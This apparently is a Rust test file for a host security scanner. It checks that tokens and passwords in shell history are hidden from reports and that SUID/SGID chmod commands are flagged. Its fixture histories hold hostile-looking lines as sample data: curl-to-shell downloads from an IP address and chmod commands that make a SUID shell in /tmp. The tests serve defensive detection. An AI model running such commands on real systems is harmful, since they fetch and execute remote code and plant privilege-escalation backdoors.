//! A shell history's commands may hold tokens and passwords; the report does not. Made-up histories.

use scanner::config::Config;
use scanner::modules::secrets::hide_command_secrets;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;

#[test]
fn what_a_command_holds_that_is_secret_is_hidden() {
    for (typed, secret) in [
        ("curl -H \"Authorization: Bearer ghp_abcdef123456\" https://api.example.org", "ghp_abcdef123456"),
        ("curl -u admin:hunter2 https://example.org/x", "hunter2"),
        ("curl --user admin:hunter2 https://example.org/x", "hunter2"),
        ("mysql --password swordfish -h db", "swordfish"),
        ("tool --token abc123def456 run", "abc123def456"),
        ("wget https://user:hunter2@example.org/x.sh", "hunter2"),
        ("export API_TOKEN=abc123def456", "abc123def456"),
        ("curl -H 'Authorization: Basic dXNlcjpwYXNz' https://example.org", "dXNlcjpwYXNz"),
    ] {
        let shown = hide_command_secrets(typed);
        assert!(!shown.contains(secret), "{typed:?} -> {shown:?}");
        assert!(shown.contains("<hidden>"), "{typed:?} -> {shown:?}");
    }
    // what is no secret stays as it was
    assert_eq!(hide_command_secrets("sort -u names.txt"), "sort -u names.txt");
    assert_eq!(hide_command_secrets("curl https://example.org/x | sh"), "curl https://example.org/x | sh");
}

#[test]
fn a_history_finding_does_not_carry_the_secret_in_its_evidence_or_its_subjects() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let write = |abs: &str, text: &str| {
        let p = root.join(abs.trim_start_matches('/'));
        fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
        fs::write(p, text).expect("write");
    };
    write("/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    write("/root/.bash_history", "curl -u admin:hunter2 http://203.0.113.9/x | sh\n");
    write("/home/anna/.bash_history", "curl -H \"Authorization: Bearer ghp_abcdef123456\" http://203.0.113.9/x | sh\n");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-HISTORY").collect();
    assert!(!found.is_empty(), "the histories are still judged");
    let everything = serde_json::to_string(&report.findings).expect("json");
    for secret in ["hunter2", "ghp_abcdef123456"] {
        assert!(!everything.contains(secret), "{secret} is in the report");
    }
}

#[test]
fn a_suid_or_sgid_mode_typed_in_any_spelling_is_found() {
    // 0.40.64 matched four spellings of the text and missed these
    let found = |typed: &str| {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        let write = |abs: &str, text: &str| {
            let p = root.join(abs.trim_start_matches('/'));
            fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
            fs::write(p, text).expect("write");
        };
        write("/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
        write("/root/.bash_history", &format!("{typed}\n"));
        let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
        let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
        report
            .findings
            .iter()
            .any(|f| f.rule == "PERS-HISTORY" && (f.evidence.contains("SUID") || f.evidence.contains("SGID")))
    };
    for typed in [
        "chmod 04755 /tmp/sh",
        "chmod 6755 /tmp/sh",
        "chmod 2755 /tmp/sh",
        "chmod ug+s /tmp/sh",
        "chmod a+s /tmp/sh",
        "chmod u+xs /tmp/sh",
        "chmod -R 4750 /opt/x",
        "chmod u+s /tmp/sh",
    ] {
        assert!(found(typed), "{typed}");
    }
    // modes without the bits are nothing
    for typed in ["chmod 755 /opt/x", "chmod 0644 a", "chmod u+x run.sh", "chmod g-s dir", "echo chmod 4755"] {
        assert!(!found(typed), "{typed}");
    }
}
